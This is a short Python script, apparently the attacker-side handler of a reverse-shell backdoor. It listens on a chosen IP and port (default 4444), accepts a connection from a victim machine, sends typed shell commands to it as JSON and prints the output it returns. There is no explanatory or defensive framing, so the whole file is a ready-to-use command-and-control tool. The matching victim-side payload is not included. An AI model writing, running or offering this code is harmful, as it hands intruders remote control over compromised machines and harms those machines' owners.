import socket
import json
import subprocess

ipInput = input("Enter the IP address to listen on (standard: 0.0.0.0): ")
ip = ipInput if ipInput else '0.0.0.0'

portInput = input("Enter the port number to listen on (standard: 4444): ")
port = int(portInput) if portInput else 4444

socketConnection = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

def reliableSend(data):
    jsonData = json.dumps(data)
    clientSocket.send(jsonData.encode())

def reliableRecv():
    data = ''
    while True:
        try:
            data = data + clientSocket.recv(1024).decode().rstrip()
            return json.loads(data)
        except ValueError:
            continue
        
def target_communication():
    while True:
        command = input("*shell~%s: " % str(clientAddress))
        reliableSend(command)
        if command.lower() == 'exit':
            break
        elif command[:3].lower() == 'cd ':
            pass
        elif command.lower() == 'clear':
            subprocess.run('clear', shell=True)
        else:
            result = reliableRecv()
            print(result)

socketConnection.bind((ip, port))
socketConnection.listen(5)
print(f"Listening for incoming connections on {ip}:{port}...")

clientSocket, clientAddress = socketConnection.accept()
print(f"Connection established with {clientAddress}")

target_communication()